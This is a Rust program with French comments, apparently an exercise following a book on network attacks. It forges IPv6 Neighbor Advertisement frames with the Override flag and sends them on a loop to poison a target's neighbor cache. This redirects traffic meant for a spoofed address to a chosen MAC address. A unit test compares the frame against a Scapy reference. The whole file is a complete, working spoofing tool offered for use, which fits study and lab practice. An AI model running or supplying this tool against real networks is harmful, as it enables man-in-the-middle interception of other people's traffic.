// Nécessite root / CAP_NET_RAW.

use pnet::datalink::{self, Channel::Ethernet, NetworkInterface};
use pnet::packet::ethernet::{EtherTypes, MutableEthernetPacket};
use pnet::packet::icmpv6::ndp::{MutableNeighborAdvertPacket, NdpOption, NdpOptionTypes, NeighborAdvertFlags};
use pnet::packet::icmpv6::{self, Icmpv6Packet, Icmpv6Types};
use pnet::packet::ip::IpNextHeaderProtocols;
use pnet::packet::ipv6::MutableIpv6Packet;
use pnet::util::MacAddr;
use std::env;
use std::net::Ipv6Addr;
use std::str::FromStr;
use std::thread;
use std::time::Duration;

fn interface_par_nom(nom: &str) -> NetworkInterface {
    datalink::interfaces()
        .into_iter()
        .find(|i| i.name == nom)
        .unwrap_or_else(|| {
            let noms: Vec<_> = datalink::interfaces().iter().map(|i| i.name.clone()).collect();
            eprintln!("Interface « {nom} » introuvable. Disponibles : {}", noms.join(", "));
            std::process::exit(1);
        })
}

fn lire<T: FromStr>(texte: &str, quoi: &str) -> T {
    texte.parse().unwrap_or_else(|_| {
        eprintln!("{quoi} invalide : {texte}");
        std::process::exit(1);
    })
}

/// Annonce de voisin : `usurpee` se trouverait à l'adresse `mac`. Comme dans le livre, `mac` est aussi
/// la source de la trame : un commutateur dirige alors vers nous ce qui est envoyé à cette adresse.
fn annonce(mac_cible: MacAddr, usurpee: Ipv6Addr, cible: Ipv6Addr, mac: MacAddr) -> [u8; 86] {
    let mut trame = [0; 86];
    let mut eth = MutableEthernetPacket::new(&mut trame).unwrap();
    eth.set_destination(mac_cible);
    eth.set_source(mac);
    eth.set_ethertype(EtherTypes::Ipv6);

    let mut ip = MutableIpv6Packet::new(&mut trame[14..]).unwrap();
    ip.set_version(6);
    ip.set_payload_length(32);
    ip.set_next_header(IpNextHeaderProtocols::Icmpv6);
    ip.set_hop_limit(255); // toute autre valeur fait ignorer l'annonce (RFC 4861)
    ip.set_source(usurpee);
    ip.set_destination(cible);

    let mut na = MutableNeighborAdvertPacket::new(&mut trame[54..]).unwrap();
    na.set_icmpv6_type(Icmpv6Types::NeighborAdvert);
    na.set_flags(NeighborAdvertFlags::Override);
    na.set_target_addr(usurpee);
    na.set_options(&[NdpOption { option_type: NdpOptionTypes::TargetLLAddr, length: 1, data: mac.octets().to_vec() }]);
    let somme = icmpv6::checksum(&Icmpv6Packet::new(&trame[54..]).unwrap(), &usurpee, &cible);
    trame[56..58].copy_from_slice(&somme.to_be_bytes());
    trame
}

fn main() {
    let args: Vec<String> = env::args().collect();
    if args.len() < 6 {
        eprintln!("Usage: exo05_ipv6_neighbor_spoof <interface> <mac_cible> <ipv6_usurpée> <ipv6_cible> <mac_annoncée> [intervalle_s]");
        eprintln!("Exemple du livre : exo05_ipv6_neighbor_spoof br0 00:00:00:00:00:0b fe80::1 fe80::2 00:00:00:00:00:0c 5");
        std::process::exit(1);
    }
    let mac_cible = lire(&args[2], "Adresse MAC de la cible");
    let usurpee = lire(&args[3], "Adresse IPv6 usurpée");
    let cible = lire(&args[4], "Adresse IPv6 de la cible");
    let mac = lire(&args[5], "Adresse MAC annoncée");
    let intervalle = args.get(6).map_or(5, |s| lire(s, "Intervalle"));
    let iface = interface_par_nom(&args[1]);

    let (mut tx, _rx) = match datalink::channel(&iface, Default::default()) {
        Ok(Ethernet(tx, rx)) => (tx, rx),
        Ok(_) => {
            eprintln!("Type de canal non supporté");
            std::process::exit(1);
        }
        Err(e) => {
            eprintln!("{e}");
            std::process::exit(1);
        }
    };

    eprintln!("Annonce à {cible}, toutes les {intervalle} s : {usurpee} est à {mac} (Ctrl-C pour arrêter)");
    let trame = annonce(mac_cible, usurpee, cible, mac);
    loop {
        tx.send_to(&trame, None).unwrap().unwrap_or_else(|e| {
            eprintln!("Envoi : {e}");
            std::process::exit(1);
        });
        thread::sleep(Duration::from_secs(intervalle));
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn annonce_du_livre_identique_a_celle_de_scapy() {
        // Ether/IPv6/ICMPv6ND_NA/ICMPv6NDOptDstLLAddr, avec les valeurs de la page 134.
        let attendue = b"\0\0\0\0\0\x0b\0\0\0\0\0\x0c\x86\xdd\
            \x60\0\0\0\0\x20\x3a\xff\xfe\x80\0\0\0\0\0\0\0\0\0\0\0\0\0\x01\xfe\x80\0\0\0\0\0\0\0\0\0\0\0\0\0\x02\
            \x88\0\x5a\x11\x20\0\0\0\xfe\x80\0\0\0\0\0\0\0\0\0\0\0\0\0\x01\x02\x01\0\0\0\0\0\x0c";
        let (b, c) = (MacAddr::new(0, 0, 0, 0, 0, 11), MacAddr::new(0, 0, 0, 0, 0, 12));
        assert_eq!(annonce(b, "fe80::1".parse().unwrap(), "fe80::2".parse().unwrap(), c), *attendue);
    }
}
